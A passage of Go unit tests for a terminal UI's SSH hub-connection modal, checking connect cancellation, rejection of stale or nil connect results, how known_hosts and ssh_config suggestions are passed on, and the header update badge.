	m, _ = pressKey(m, "+")
	// Selected suggestion is known_hosts -> should pass Target ("ubuntu@198.51.100.20")!
	var cmd tea.Cmd
	m, cmd = pressKey(m, "enter")
	staleGen := m.connectGen
	if !m.hubModal.connecting {
		t.Fatal("expected connecting=true")
	}
	// Start the async cmd goroutine via a quick non-blocking kick.
	go func() {
		if cmd != nil {
			_ = cmd()
		}
	}()
	select {
	case <-bhm.startedCh:
	case <-time.After(2 * time.Second):
		t.Fatal("timed out waiting for ConnectNewHub to start")
	}
	bhm.mu.Lock()
	gotTarget := bhm.lastTarget
	bhm.mu.Unlock()
	if gotTarget != "ubuntu@198.51.100.20" {
		t.Fatalf("expected known_hosts suggestion to pass Target, got %q", gotTarget)
	}

	// Press Esc to cancel in-flight connect!
	m, _ = pressKey(m, "esc")
	select {
	case <-bhm.canceledCh:
	case <-time.After(2 * time.Second):
		t.Fatal("expected Esc to cancel in-flight ConnectNewHub context")
	}
	if m.hubModal.connecting || m.overlay != overlayNone {
		t.Fatalf("expected connecting=false and overlay closed on Esc, connecting=%v overlay=%v", m.hubModal.connecting, m.overlay)
	}

	// Open Confirm Modal, then inject a STALE completion from staleGen -> MUST be ignored!
	m.overlay = overlayConfirm
	staleBackend := newFakeBackend("hijack-hub")
	defer staleBackend.closeStream()
	next, _ := m.Update(hubConnectStepMsg{
		gen:  staleGen,
		step: connectStep{done: true, backend: staleBackend, name: "hijack-hub"},
	})
	m = next.(Model)
	if m.backend != origBackend {
		t.Fatal("SECURITY BUG: stale hubConnectStepMsg hijacked m.backend")
	}
	if m.overlay != overlayConfirm {
		t.Fatal("stale hubConnectStepMsg dismissed active Confirm Modal")
	}

	// 3. Reject backend == nil (both direct nil and unexpectedly closed channel) without wiping working backend!
	m.overlay = overlayHubs
	next, _ = m.Update(hubConnectStepMsg{
		gen:  m.connectGen,
		step: connectStep{done: true, backend: nil, err: nil},
	})
	m = next.(Model)
	if m.backend != origBackend {
		t.Fatal("nil backend completion wiped working m.backend!")
	}
	closedCh := make(chan connectStep)
	close(closedCh)
	closedMsg := waitConnectStepCmd(ctx, m.connectGen, closedCh)()
	next, _ = m.Update(closedMsg)
	m = next.(Model)
	if m.backend != origBackend {
		t.Fatal("closed step channel wiped working m.backend!")
	}
}

type v051CaptureHubManager struct {
	mu            sync.Mutex
	connectTarget string
	connectName   string
	suggestions   []SSHHostSuggestion
	nextBackend   Backend
}

func (h *v051CaptureHubManager) ListHubs() []SavedHub { return nil }

func (h *v051CaptureHubManager) DiscoverSSHHosts() []SSHHostSuggestion { return h.suggestions }

func (h *v051CaptureHubManager) SwitchHub(context.Context, string) (Backend, error) {
	return h.nextBackend, nil
}

func (h *v051CaptureHubManager) ConnectNewHub(_ context.Context, target, name string, _ func(string)) (Backend, error) {
	h.mu.Lock()
	h.connectTarget = target
	h.connectName = name
	b := h.nextBackend
	h.mu.Unlock()
	return b, nil
}

func (h *v051CaptureHubManager) RemoveHub(string) error { return nil }

func TestV051_TUI_SmartConnectKnownHostsIPv6AndCustomPortOmitsInvalidAliasName(t *testing.T) {
	hm := &v051CaptureHubManager{
		suggestions: []SSHHostSuggestion{
			{
				Alias:  "[2001:db8::1]:2222",
				Target: "[2001:db8::1]:2222",
				Source: "known_hosts",
			},
			{
				Alias:  "prod-eu-1",
				Target: "prod-eu-1",
				Source: "ssh_config",
			},
		},
	}
	m := NewModel(Options{HubManager: hm})
	m.overlay = overlayHubs
	m.hubModal.connectMode = true
	m.hubModal.focus = connectFocusSuggestions
	m.hubModal.suggestions = hm.suggestions
	m.hubModal.selectedSuggIdx = 0

	// 1. Selecting known_hosts IPv6:port entry MUST pass target="[2001:db8::1]:2222" and name=""!
	rawConn1, cmd := m.handleSmartConnectKey(tea.KeyMsg{Type: tea.KeyEnter})
	m = rawConn1.(Model)
	if cmd == nil {
		t.Fatal("expected connect command")
	}
	time.Sleep(30 * time.Millisecond)
	hm.mu.Lock()
	gotTarget, gotName := hm.connectTarget, hm.connectName
	hm.mu.Unlock()
	if gotTarget != "[2001:db8::1]:2222" || gotName != "" {
		t.Fatalf("known_hosts IPv6:port passed (target=%q, name=%q), want ([2001:db8::1]:2222, \"\")", gotTarget, gotName)
	}

	// 2. Selecting valid ssh_config alias preserves both target and name!
	m.hubModal.connecting = false
	m.hubModal.selectedSuggIdx = 1
	rawConn2, cmd := m.handleSmartConnectKey(tea.KeyMsg{Type: tea.KeyEnter})
	m = rawConn2.(Model)
	if cmd == nil {
		t.Fatal("expected connect command for ssh_config")
	}
	time.Sleep(30 * time.Millisecond)
	hm.mu.Lock()
	gotTarget, gotName = hm.connectTarget, hm.connectName
	hm.mu.Unlock()
	if gotTarget != "prod-eu-1" || gotName != "prod-eu-1" {
		t.Fatalf("ssh_config passed (target=%q, name=%q), want (prod-eu-1, prod-eu-1)", gotTarget, gotName)
	}
}

func TestV051HeaderUpdateBadgeRendering(t *testing.T) {
	m := NewModel(Options{
		Version:                "v0.5.0",
		UpdateAvailableVersion: "v0.5.1",
	})
	wide := stripANSI(m.renderHeader(120))
	if !strings.Contains(wide, "v0.5.1") || !strings.Contains(wide, "vigil upd") {
		t.Fatalf("expected wide header to show update pill, got:\n%s", wide)
	}
	narrow := stripANSI(m.renderHeader(64))
	if strings.Contains(narrow, "vigil upd") {
		t.Fatalf("narrow header should trim update badge before critical status pills:\n%s", narrow)
	}
}
